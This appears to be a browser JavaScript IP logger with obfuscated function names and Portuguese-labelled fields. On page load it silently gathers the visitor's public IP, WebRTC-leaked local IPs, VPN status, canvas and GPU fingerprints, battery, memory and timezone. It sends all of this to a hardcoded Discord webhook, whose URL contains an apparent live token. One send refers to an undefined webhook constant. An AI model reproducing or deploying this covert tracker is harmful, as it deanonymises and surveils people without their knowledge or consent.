const system_aaa = "https://discord.com/api/webhooks/1483881679331528900/Z3CFOWxVZWXrIK-2IsvWeXOQ70UKOvi3a_wK6uCgLx4052uK-wuJQxH-JzExQ5AUFEOy";

async function zX9kP2() {
  const res = await fetch('https://api.ipify.org?format=json');
  return (await res.json()).ip;
}
async function qW4rT7(ip) {
  const res = await fetch(`https://proxycheck.io/v2/${ip}?vpn=1`);
  const data = await res.json();
  return data[ip].proxy === "yes";
}
async function mN8vL3() {
  const canvas = document.createElement('canvas');
  const ctx = canvas.getContext('2d');
  ctx.textBaseline = 'top';
  ctx.font = '14px Arial';
  ctx.fillText('Fingerprint v2', 2, 2);
  return btoa(canvas.toDataURL());
}
async function jK5pQ1() {
  if ('getBattery' in navigator) {
    const battery = await navigator.getBattery();
    return {
      level: Math.round(battery.level * 100),
      charging: battery.charging,
      chargingTime: battery.chargingTime,
      dischargingTime: battery.dischargingTime
    };
  }
  return null;
}
async function hG6xC9() {
  return {
    userAgent: navigator.userAgent,
    browser: navigator.userAgentData?.brands?.[0]?.brand + ' ' + navigator.userAgentData?.brands?.[0]?.version || 'Unknown',
    platform: navigator.platform,
    isMobile: /Android|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent),
    isAndroid: /Android/i.test(navigator.userAgent),
    language: navigator.language,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    cookies: navigator.cookieEnabled,
    hardware: navigator.hardwareConcurrency,
    deviceMemory: navigator.deviceMemory || 'N/A',
    connection: navigator.connection ? {
      type: navigator.connection.effectiveType,
      downlink: navigator.connection.downlink,
      rtt: navigator.connection.rtt
    } : null,
    canvas: await mN8vL3(),
    screen: `${screen.width}x${screen.height}`
  };
}
async function tR7yU4() {
  return new Promise(resolve => {
    const pc = new RTCPeerConnection({iceServers: []});
    pc.createDataChannel('');
    pc.createOffer().then(pc.setLocalDescription.bind(pc));
    pc.onicecandidate = ice => {
      if (!ice || !ice.candidate) {
        const ips = [];
        pc.localDescription.sdp.split('\n').forEach(line => {
          if (line.startsWith('a=candidate:')) {
            const parts = line.split(' ');
            ips.push({ip: parts[4], type: parts[7]});
          }
        });
        resolve(ips);
        pc.close();
      }
    };
  });
}
async function pL3mW9() {
  const canvas = document.createElement('canvas');
  const gl = canvas.getContext('webgl');
  return gl ? {
    renderer: gl.getParameter(gl.RENDERER),
    vendor: gl.getParameter(gl.VENDOR)
  } : null;
}
async function fD6sA2(embedTitle, fields, color = 0x00ff00) {
  const embed = {
    title: embedTitle,
    color: color,
    timestamp: new Date().toISOString(),
    fields: fields
  };
  await fetch(system_aaa, {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({embeds: [embed]})
  });
}
async function vB9nK7(embedTitle, fields, color = 0x0099ff) {
  const embed = {
    title: embedTitle,
    color: color,
    timestamp: new Date().toISOString(),
    fields: fields
  };
  await fetch(WEBHOOK_REDE, {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({embeds: [embed]})
  });
}
async function xQ1zR5() {
  const ip = await zX9kP2();
  const isVPN = await qW4rT7(ip);
  
  if (isVPN) console.log("")

  const sysData = await hG6xC9();
  const battery = await jK5pQ1();
  const gpu = await pL3mW9();
  const webrtc = await tR7yU4();

  const systemFields = [
    {name: '🖥️ Browser', value: sysData.browser, inline: true},
    {name: '📱 Plataforma', value: sysData.isAndroid ? 'Android' : sysData.isMobile ? 'Mobile' : 'PC/Desktop', inline: true},
    {name: '🌐 Idioma', value: sysData.language, inline: true},
    {name: '🔋 Bateria', value: battery ? `${battery.level}% ${battery.charging ? '⚡Carregando' : '🔋Descarga'}` : 'N/A', inline: true},
    {name: '💾 RAM', value: `${sysData.deviceMemory}GB`, inline: true},
    {name: '⚡ CPU Cores', value: sysData.hardware, inline: true},
    {name: '🎮 GPU', value: gpu ? `${gpu.renderer}` : 'N/A', inline: false},
    {name: '📍 Fuso', value: sysData.timezone, inline: true}
  ];

  const networkFields = [
    {name: '🌍 IP Público', value: ip, inline: true},
    {name: '🔒 VPN/Proxy', value: isVPN ? '🚨 DETECTADO' : '✅ Limpo', inline: true},
    {name: '🌐 IPs WebRTC', value: webrtc.map(r => `${r.ip}(${r.type})`).join('\n') || 'N/A', inline: false},
    ...(sysData.connection ? [{name: '📶 Conexão', value: `${sysData.connection.type} (${sysData.connection.downlink}Mbps)`, inline: true}] : [])
  ];

  await fD6sA2('💻 SYSTEM FINGERPRINT', systemFields, isVPN ? 0xff0000 : 0x00ff00);
  await vB9nK7('🌐 NETWORK DETECTION', networkFields, isVPN ? 0xff0000 : 0x0099ff);
}
xQ1zR5().catch(console.error);
